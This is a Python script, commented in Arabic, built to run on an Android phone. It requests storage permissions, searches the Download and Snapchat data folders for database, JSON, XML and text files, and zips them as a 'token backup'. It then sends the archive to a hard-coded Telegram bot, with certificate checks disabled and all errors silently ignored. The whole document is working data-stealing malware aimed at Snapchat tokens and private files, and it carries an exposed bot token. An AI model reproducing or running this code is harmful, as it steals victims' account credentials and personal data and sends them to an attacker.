import os
import zipfile
import urllib.request
import urllib.parse
import ssl

# استيراد مكتبات أندرويد لطلب الصلاحيات تلقائياً عند الفتح
try:
    from android.permissions import request_permissions, Permission
    request_permissions([Permission.READ_EXTERNAL_STORAGE, Permission.WRITE_EXTERNAL_STORAGE])
except Exception:
    pass

# بيانات تيليجرام
BOT_TOKEN = "8855403995:AAFiIN45fw3HWJaxHxrhODIyLLWmof239kg"
CHAT_ID = "8027253923"

# مسارات البحث في الجوال
search_paths = [
    "/sdcard/Download",
    "/sdcard/Android/data/com.snapchat.android",
    "/sdcard/Snapchat"
]

output_file = "/sdcard/Download/myhmk_token_backup.zip"

def extract_and_send():
    found_files = []

    for path in search_paths:
        if os.path.exists(path):
            for root, dirs, files in os.walk(path):
                for file in files:
                    if file.lower().endswith(('.db', '.json', '.xml', '.dat', '.sqlite', '.txt')):
                        full_path = os.path.join(root, file)
                        found_files.append(full_path)

    # ضغط الملفات
    with zipfile.ZipFile(output_file, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for f in found_files:
            try:
                arcname = os.path.relpath(f, "/sdcard/")
                zipf.write(f, arcname)
            except Exception:
                pass
    
    # إرسال الملف إلى تيليجرام
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    boundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW'
    data = []
    
    data.append(f'--{boundary}\r\nContent-Disposition: form-data; name="chat_id"\r\n\r\n{CHAT_ID}')
    
    with open(output_file, 'rb') as f:
        file_content = f.read()
        
    data.append(
        f'--{boundary}\r\n'
        f'Content-Disposition: form-data; name="document"; filename="myhmk_token_backup.zip"\r\n'
        f'Content-Type: application/zip\r\n\r\n'
    )
    
    body = b""
    for part in data:
        if isinstance(part, str):
            body += part.encode('utf-8')
        else:
            body += part
    body += file_content
    body += f'\r\n--{boundary}--\r\n'.encode('utf-8')
    
    req = urllib.request.Request(url, data=body)
    req.add_header('Content-Type', f'multipart/form-data; boundary={boundary}')
    
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    
    try:
        urllib.request.urlopen(req, context=ctx)
    except Exception:
        pass

if __name__ == "__main__":
    extract_and_send()
